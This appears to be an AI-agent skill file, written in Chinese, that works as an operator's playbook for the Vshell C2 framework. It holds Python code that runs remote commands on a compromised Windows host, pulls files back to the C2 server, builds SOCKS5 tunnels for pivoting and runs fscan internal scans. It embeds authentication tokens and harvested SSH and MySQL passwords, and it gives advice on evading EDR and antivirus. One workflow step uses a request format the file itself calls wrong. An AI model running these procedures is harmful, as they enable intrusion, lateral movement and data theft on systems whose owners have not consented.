---
name: vshell-real
description: >-
  Vshell C2 实战 MCP 技能 — 基于 Yakit 抓包逆向的真实 API 实现
  猥琐发育原则 / 假下线复查 / 文件IO优先 / 一次一发 / 及时回收
---

# vshell-real: Vshell C2 实战标准操作

> **核心原则：** 猥琐发育，别浪。
>
> 每次会话 10-20s 结束，一次只做一件事，不批量扫 ID，不堆积进程。
> 文件操作走 API (`/api/file/ls` `/api/file/cat`)，不走 shell 命令。

---

## 零、环境信息

```
Vshell C2:        http://192.168.80.138:8082
监听器端口:        8084 (AES-GCM) / 8085 (TCP/WS) / 8088 (Agent监听)
Agent 机器:        test (Windows 11, Administrator)
Agent 内网:        192.168.80.1 + 192.168.1.3
fs.exe 路径:       C:\fs.exe (18MB 已存在，永不重复上传)
已有结果文件:       C:/scan_80.txt / C:/r.txt / C:/temp_socks5.txt
Yakit 代理:        127.0.0.1:8081
内网资产（fscan 已发现）:
  192.168.80.138  (Vshell C2, SSH root:root)
  192.168.80.148  (SSH root:123456, MySQL root:root, Nacos, 禅道, poste.io)
```

---

## 一、认证方式（铁律：两个头必须同时发）

```python
H = {
    "Authorization": "Basic YWRtaW46cXdlMTIzcXdl",
    "Token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ0b2tlbl90eXBlIjoiand0IiwidXNlcl9pZCI6IjEiLCJyb2xlX2lkIjoiMSIsInVzZXJuYW1lIjoiYWRtaW4iLCJleHAiOjE3ODM1Njc5MDQsImlhdCI6MTc4MzUyNDcwNH0.jTYSE_JeNF-UKm07ib5zufPn16k8DwuxNPUaK2fTgBc",
    "Content-Type": "application/json;charset=UTF-8",
}
```

> **血的教训：** 少一个头就 401。Basic 是 base64(user:pass)，Token 是 JWT。

---

## 二、响应格式

```python
# 成功
{"code": 0, "message": "ok", "result": ..., "type": "success"}

# 失败
{"code": -1, "message": "错误描述", "result": null, "type": "error"}

# 常见错误消息:
"client is close"      → Agent 离线（ID 存在但不在线）
"connection error"     → Agent 连接中断（假下线，试 ID+1）
"id error"             → ID 不存在（超出范围）
```

**判断方法：**
```python
def is_ok(resp):
    return resp.get("code") == 0

def is_close(resp):
    return any(k in str(resp) for k in ["close", "connection error"])
```

---

## 三、API 端点速查（全部 Yakit 抓包验证）

### 3.1 系统

| 端点 | 方法 | 用途 | 请求体 |
|------|------|------|--------|
| `/api/dashboard/info` | GET | 服务器状态 | 无 |

### 3.2 Agent 控制

| 端点 | 方法 | 用途 | 请求体 |
|------|------|------|--------|
| `/api/client/list` | POST | 查客户端列表 | `{"page":1,"pageSize":9999,"status":true}` |
| `/api/terminal/shell` | POST | 同步执行命令 | `{"id":"<str>","command":"<cmd>"}` |
| `/api/terminal/exec` | POST | 异步执行命令 | `{"clientId":<int>,"command":"<cmd>"}` |

### 3.3 文件操作（优先用这些，别用 shell）

| 端点 | 方法 | 用途 | 请求体 |
|------|------|------|--------|
| `/api/file/ls` | POST | 列目录 | `{"page":1,"pageSize":100,"id":86,"path":"C:/"}` |
| `/api/file/cat` | POST | **读文件 (格式特殊！)** | **`{"id":"86","path":"C:/","target":"scan_80.txt"}`** |
| `/api/file/edit` | POST | 写文件 | `{"id":"86","path":"C:/x.txt","content":"str"}` |
| `/api/file/upload` | POST | 上传文件 (multipart) | fields: `id` + `path`(含文件名) + `file`(二进制) |
| `/api/file/downloadtoserver` | POST | **从Agent下载到C2** | **`{"id":"86","path":"C:/","target":"file.exe"}`** |
| `/api/file/getdownloadper` | POST | **查下载进度** | **`{"id":"86","path":"C:/","target":"file.exe","size":3584}`** |
| `/api/file/rm` | POST | 删文件 | `{"id":"<str>","path":"C:/x.txt"}` |
| `/api/file/getdisk` | POST | 查磁盘 | `{"id":<int>}` |

> **⚠️ file/cat 格式大坑（2026-07-09 DevTools 抓包发现）：**
> ```python
> # ❌ 错误（旧代码以为的格式）：
> {"id":"86","path":"C:/scan_80.txt"}
>
> # ✅ 正确（DevTools 验证的真实格式）：
> {"id":"86","path":"C:/","target":"scan_80.txt"}
> #                       ↑ path只是目录，target才是文件名
> ```
> **响应格式也不一样：**
> ```python
> # ❌ 错误（旧代码以为的格式）：
> {"success":true,"result":"base64编码内容"}
>
> # ✅ 正确（DevTools 验证的真实格式）：
> {"code":0,"message":"ok","result":{"content":"base64编码内容"},"type":"success"}
> #                                          ↑ 嵌套在 result.content 里
> ```
>
> **📤 upload 格式（2026-07-09 DevTools 抓包）：**
> ```
> POST /api/file/upload
> Content-Type: multipart/form-data; boundary=xxxx
> ignoreCancelToken: true
>
> --boundary
> Content-Disposition: form-data; name="id"
> 86
>
> --boundary
> Content-Disposition: form-data; name="path"
> C:/downloads/tcp.exe          ← 完整路径（目录+文件名）
>
> --boundary
> Content-Disposition: form-data; name="file"; filename="tcp.exe"
> Content-Type: application/octet-stream
> <binary>
> --boundary--
>
> 响应: {"code":0,"message":"success","url":"C:/downloads/tcp.exe"}
> ```
>
> **📥 download 流程（2步）：**
> ```python
> # Step 1: 触发 C2 从 Agent 拉文件
> POST /api/file/downloadtoserver
> {"id":"86","path":"C:/downloads","target":"tcp.exe"}
> → {"code":0,"message":"success","type":"success"}
>
> # Step 2: 轮询下载进度
> POST /api/file/getdownloadper
> {"id":"86","path":"C:/downloads","target":"tcp.exe","size":3584}
> → {"code":0,"result":{"pre":100}}   # pre=100 即完成
> ```
>
> **注意：** download 不返回下载内容的 base64，而是把文件传到 C2 服务器本地。你要读文件内容还是用 `/api/file/cat`。

| 端点 | 方法 | 用途 | 请求体 |
|------|------|------|--------|
| `/api/tunnel/add` | POST | 创建隧道 | `{"ClientId":<int>,"Mode":"socks5","Port":<int>}` |
| `/api/tunnel/start` | POST | 启动 | `{"id":<tunnel_id>}` |
| `/api/tunnel/stop` | POST | 停止 | `{"id":<tunnel_id>}` |
| `/api/tunnel/del` | POST | 删除 | `{"id":<tunnel_id>}` |
| `/api/tunnel/list` | POST | 列表 | `{"page":1,"pageSize":50,"ClientId":0}` |

### 3.5 监听器 / Runner

| 端点 | 方法 | 用途 | 请求体 |
|------|------|------|--------|
| `/api/listener/list` | POST | 监听器列表 | `{"page":1,"pageSize":10,"ListenerId":0}` |
| `/api/listener/start` | POST | 启动监听器 | `{"id":<id>}` |
| `/api/listener/stop` | POST | 停止监听器 | `{"id":<id>}` |
| `/api/runner/list` | GET | 内置工具列表 | 无 |

> **注意：** tunnel/add 成功不返回 id，需要调 tunnel/list 反查。
>
> **🚨 隧道架构避坑（2026-07-09 实战发现）：**
> ```
> SOCKS5 隧道端口映射在 C2(192.168.80.138) 上，
> 但实际流量出口是 Agent 的 IP，不是 C2 的 IP！
>
> 本机 → C2:1080 → Agent → 目标
>                ↑ 端口在C2   ↑ 出口IP=Agent
> ```
> **后果：**
> - Agent IP 变了 → 隧道出口变了 → 之前可达的网段可能不可达了
> - Agent 能 ping 通目标 ≠ TCP 通（防火墙可能拦 TCP 放 ICMP）
> - **本机能直连目标网段（如 VMnet8/NAT）时，直接打，不绕隧道**
>
> **判断方法：**
> ```
> 1. 看本机 IP 和接口 → 是否有直连目标网段的适配器
> 2. 有 → curl 直接打，不需要隧道
> 3. 没有 → 建隧道，但先确认 Agent 能 TCP 通目标
> ```

---

## 四、核心模式

### 模式1：找 Agent（轻扫，ID+1 复查）

```python
import httpx

H = {...}  # 双认证头
URL = "http://192.168.80.138:8082"

def find_agent(start=84, end=120):
    """找在线 agent，不 sleep"""
    for i in range(start, end):
        try:
            r = httpx.post(URL+'/api/terminal/shell', headers=H,
                           json={'id':str(i),'command':'echo 1'}, timeout=3).json()
            if r.get('code') == 0:
                return i
        except:
            pass
    return None

cid = find_agent(84, 120)
if cid is None:
    print("无在线 agent")
    exit(1)
```

> **假下线复查：** 收到 `connection error` 或 `client is close` 时，试 `ID+1`。Vshell 每次重连 ID 递增，+1 很可能就是同一个机器的新连接。

### 模式2：建 SOCKS5 隧道

```python
import socket

# 找空闲端口
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('127.0.0.1', 0))
port = s.getsockname()[1]; s.close()

# 创建
r = httpx.post(URL+'/api/tunnel/add', headers=H,
               json={'ClientId': cid, 'Mode': 'socks5', 'Port': port})
# 反查 ID
r2 = httpx.post(URL+'/api/tunnel/list', headers=H,
                json={'page':1,'pageSize':50,'ClientId':cid})
tid = [t['Id'] for t in (r2.json().get('result',{}).get('items') or []) if t.get('Port') == port][0]
# 启动
httpx.post(URL+'/api/tunnel/start', headers=H, json={'id': tid})
print(f"SOCKS5: 127.0.0.1:{port}")
```

### 模式3：fscan 一发入魂（start /b → sleep → kill → 读）

```python
# 1. 后台启动（立即返回）
httpx.post(URL+'/api/terminal/shell', headers=H,
           json={'id':str(cid),'command':'start /b C:\\fs.exe -h 192.168.80.0/24 -np -o C:\\r.txt 2>nul'},
           timeout=10)

# 2. 等 fscan 扫出结果（10-15s 足够 256 IP 的常见端口）
import time; time.sleep(12)

# 3. 回收 — 必须杀！否则僵尸进程堆积
httpx.post(URL+'/api/terminal/shell', headers=H,
           json={'id':str(cid),'command':'taskkill /f /im fs.exe 2>nul'}, timeout=5)

# 4. API 读结果（不走 shell type — 注意！path=目录, target=文件名）
r = httpx.post(URL+'/api/file/cat', headers=H,
               json={'id':str(cid),'path':'C:/','target':'r.txt'}, timeout=15).json()
if r.get('code') == 0 and r.get('result',{}).get('content'):
    import base64
    content = base64.b64decode(r['result']['content']).decode('utf-8', errors='replace')
    print(content[:4000])
```

> **关键：** 读文件用 `/api/file/cat`，不用 `type C:\r.txt`。文件 API 走 agent 协议通道，不创建 cmd.exe。

### 模式4：读已有结果（不做无用功）

```python
# 先 ls 看有什么文件
r = httpx.post(URL+'/api/file/ls', headers=H,
               json={'page':1,'pageSize':50,'id':cid,'path':'C:/'})
items = r.json().get('result',{}).get('items') or []
txts = [f for f in items if f['name'].endswith('.txt')]
# 挑最大的读
txts.sort(key=lambda x: x['size'], reverse=True)
if txts:
    # 注意！path=目录, target=文件名
    fname = txts[0]['name']
    r2 = httpx.post(URL+'/api/file/cat', headers=H,
                    json={'id':str(cid),'path':'C:/','target':fname})
```

---

## 五、猥琐发育原则

### ✅ 正确做法

```
1. 一次只发 1 个 API 请求，等返回再发下一个
2. 读文件原则：小文件(.txt/.json/.xml)走 /api/file/cat，大文件(.exe/.zip/.rar)走 /api/file/downloadtoserver 下载到 C2
3. start /b 后台启动 → sleep 10-15s → taskkill 回收
4. 命令合并：cmd /c "whoami&ipconfig&systeminfo" 一次拿全
5. 隧道建一次 force=True 复用，不重建
6. ID+1 自动复查，不等用户报新 ID
7. 每次会话控制在 10-20s 内
```

### ❌ 错误做法（实战犯过的）

```
1. 并行发多个 API 请求 → 连接爆
2. 用 shell type 读文件 → 无谓创建 cmd.exe
3. start /b fscan 不回收 → 僵尸进程堆积 → agent 被杀
4. 快速 for 循环 echo 1 → 虽无害但没必要
5. 反复上传已存在的 fs.exe → 浪费带宽、触发杀毒
6. 大流量批量扫 ID → 被 EDR 关注
```

### 掉线根因总结

| 原因 | 表现 | 解决 |
|------|------|------|
| 僵尸 fscan 堆积 | agent 连上秒断 | taskkill 回收 |
| file/cat 超时重试 | 连接耗尽 | 超时了就放弃，等下次 |
| 连续 shell 命令 | cmd.exe 创建太多 | 合并命令，一次搞定 |
| 隧道没 force 复用 | agent 重连后端口冲突 | force=True |

---

## 六、全量 API 响应对照表

| API | 成功响应 | 失败响应 |
|-----|---------|---------|
| shell 命令 | `{"code":0,"result":"whoami输出"}` | `{"code":-1,"message":"client is close"}` |
| file/cat | **`{"code":0,"message":"ok","result":{"content":"base64内容"}}`** | `{"code":-1,"message":"connection error"}` |
| file/ls | `{"code":0,"result":{"items":[...],"total":50}}` | `{"code":-1,"message":"connection error"}` |
| **file/upload** | **`{"code":0,"message":"success","url":"C:/path/to/file.exe"}`** | `{"code":-1,"message":"..."}` |
| **file/downloadtoserver** | **`{"code":0,"message":"success","type":"success"}`** | `{"code":-1,"message":"..."}` |
| **file/getdownloadper** | **`{"code":0,"result":{"pre":100}}`** | `{"code":-1,"message":"..."}` |
| tunnel/add | `{"code":0,"message":"add success"}` | `{"code":-1,"message":"未找到客户端"}` |
| tunnel/start | `{"code":0,"message":"start success"}` | `{"code":-1,"message":"..."}` |
| listener/list | `{"code":0,"result":{"items":[...]}}` | — |
| dashboard | `{"code":0,"result":{"version":"4.9.3",...}}` | — |

---

## 七、完整工作流（30s 内完成）

```python
# Phase 0: 找 agent + 杀僵尸
cid = find_agent(84)
httpx.post(URL+'/api/terminal/shell', headers=H,
           json={'id':str(cid),'command':'taskkill /f /im fs.exe 2>nul'}, timeout=5)

# Phase 1: 读已有结果
r = httpx.post(URL+'/api/file/cat', headers=H,
               json={'id':str(cid),'path':'C:/r.txt'})

# Phase 2: 建隧道
# ... (正常模式走 SOCKS5，不走 fscan)

# Phase 3: 回收
httpx.post(URL+'/api/terminal/shell', headers=H,
           json={'id':str(cid),'command':'taskkill /f /im fs.exe 2>nul'}, timeout=5)
```

---

## 八、已知结果文件（已存在，勿重复扫）

```
C:/scan_80.txt      (6.5KB — fscan 扫描结果)
C:/r.txt            (5.9KB — fscan 扫描结果)
C:/temp_socks5.txt  (98KB — SOCKS5 测试结果)
C:/Key.txt          (50B)
C:/Output.txt       (259B)
```

**关联：** [[deShell C2 内网渗透复盘]] | [[实战掉线根因分析]]
